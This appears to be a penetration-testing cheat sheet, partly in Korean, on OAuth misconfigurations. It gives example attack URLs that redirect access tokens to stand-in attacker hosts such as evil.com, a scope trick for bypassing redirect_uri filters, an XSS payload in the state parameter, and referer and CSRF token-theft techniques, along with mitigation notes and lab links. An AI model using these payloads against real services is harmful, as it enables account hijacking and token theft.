# OAuth Misconfiguration

> OAuth는 사용자의 인증 정보를 노출하지 않고도 서드파티 애플리케이션이 사용자 데이터에 접근할 수 있게 해 주는 권한 부여 프레임워크로, 널리 쓰이고 있습니다. OAuth를 잘못 설정하거나 구현하면 심각한 보안 취약점이 생길 수 있습니다. 이 문서에서는 흔히 발생하는 OAuth 설정 오류와 잠재적인 공격 경로, 위험을 줄이기 위한 권장 사항을 살펴봅니다.

## Summary

- [Stealing OAuth Token via referer](#stealing-oauth-token-via-referer)
- [Grabbing OAuth Token via redirect_uri](#grabbing-oauth-token-via-redirect_uri)
- [Executing XSS via redirect_uri](#executing-xss-via-redirect_uri)
- [OAuth Private Key Disclosure](#oauth-private-key-disclosure)
- [Authorization Code Rule Violation](#authorization-code-rule-violation)
- [Cross-Site Request Forgery](#cross-site-request-forgery)
- [Labs](#labs)
- [References](#references)

## Stealing OAuth Token via referer

> Do you have HTML injection but can't get XSS? Are there any OAuth implementations on the site? If so, setup an img tag to your server and see if there's a way to get the victim there (redirect, etc.) after login to steal OAuth tokens via referer - [@abugzlife1](https://twitter.com/abugzlife1/status/1125663944272748544)

## Grabbing OAuth Token via redirect_uri

Redirect to a controlled domain to get the access token

```powershell
https://www.example.com/signin/authorize?[...]&redirect_uri=https://demo.example.com/loginsuccessful
https://www.example.com/signin/authorize?[...]&redirect_uri=https://localhost.evil.com
```

Redirect to an accepted Open URL in to get the access token

```powershell
https://www.example.com/oauth20_authorize.srf?[...]&redirect_uri=https://accounts.google.com/BackToAuthSubTarget?next=https://evil.com
https://www.example.com/oauth2/authorize?[...]&redirect_uri=https%3A%2F%2Fapps.facebook.com%2Fattacker%2F
```

OAuth를 구현할 때는 도메인 전체를 허용 목록에 등록하지 마세요. “redirect_uri”가 Open Redirect를 가리키지 않도록 필요한 URL만 개별적으로 허용해야 합니다.

Sometimes you need to change the scope to an invalid one to bypass a filter on redirect_uri:

```powershell
https://www.example.com/admin/oauth/authorize?[...]&scope=a&redirect_uri=https://evil.com
```

## Executing XSS via redirect_uri

```powershell
https://example.com/oauth/v1/authorize?[...]&redirect_uri=data%3Atext%2Fhtml%2Ca&state=<script>alert('XSS')</script>
```

## OAuth Private Key Disclosure

Some Android/iOS app can be decompiled and the OAuth Private key can be accessed.

## Authorization Code Rule Violation

> 클라이언트는 동일한 authorization code를 두 번 이상 사용해서는 안 됩니다(MUST NOT).  

authorization code가 재사용되면 authorization server는 해당 요청을 반드시 거부해야 합니다(MUST).
또한 가능하면 해당 authorization code를 바탕으로 이전에 발급한 모든 token을 폐기하는 것이 좋습니다(SHOULD).

## Cross-Site Request Forgery

Applications that do not check for a valid CSRF token in the OAuth callback are vulnerable. This can be exploited by initializing the OAuth flow and intercepting the callback (`https://example.com/callback?code=AUTHORIZATION_CODE`). This URL can be used in CSRF attacks.

> 클라이언트는 redirection URI에 CSRF 방어 조치를 반드시 구현해야 합니다(MUST). 일반적으로 redirection URI의 endpoint로 보내는 모든 요청에 해당 요청과 user-agent의 인증 상태를 연결하는 값을 포함하도록 요구합니다. 클라이언트가 권한을 요청할 때는 "state" 요청 매개변수로 이 값을 authorization server에 전달하는 것이 좋습니다(SHOULD).

## Labs

- [PortSwigger - Authentication bypass via OAuth implicit flow](https://portswigger.net/web-security/oauth/lab-oauth-authentication-bypass-via-oauth-implicit-flow)
- [PortSwigger - Forced OAuth profile linking](https://portswigger.net/web-security/oauth/lab-oauth-forced-oauth-profile-linking)
- [PortSwigger - OAuth account hijacking via redirect_uri](https://portswigger.net/web-security/oauth/lab-oauth-account-hijacking-via-redirect-uri)
- [PortSwigger - Stealing OAuth access tokens via a proxy page](https://portswigger.net/web-security/oauth/lab-oauth-stealing-oauth-access-tokens-via-a-proxy-page)
- [PortSwigger - Stealing OAuth access tokens via an open redirect](https://portswigger.net/web-security/oauth/lab-oauth-stealing-oauth-access-tokens-via-an-open-redirect)

## References

- [All your Paypal OAuth tokens belong to me - asanso - November 28, 2016](https://web.archive.org/web/20161130191804/http://blog.intothesymmetry.com:80/2016/11/all-your-paypal-tokens-belong-to-me.html)
- [OAuth 2 - How I have hacked Facebook again (..and would have stolen a valid access token) - asanso - April 8, 2014](https://web.archive.org/web/20140411210456/http://intothesymmetry.blogspot.ch:80/2014/04/oauth-2-how-i-have-hacked-facebook.html)
- [How I hacked Github again - Egor Homakov - February 7, 2014](https://web.archive.org/web/20140302195803/http://homakov.blogspot.ch:80/2014/02/how-i-hacked-github-again.html)
- [How Microsoft is giving your data to Facebook… and everyone else - Andris Atteka - September 16, 2014](https://web.archive.org/web/20151221013410/http://andrisatteka.blogspot.ch:80/2014/09/how-microsoft-is-giving-your-data-to.html)
- [Bypassing Google Authentication on Periscope's Administration Panel - Jack Whitton - July 20, 2015](https://web.archive.org/web/20250113205505/https://whitton.io/articles/bypassing-google-authentication-on-periscopes-admin-panel/)
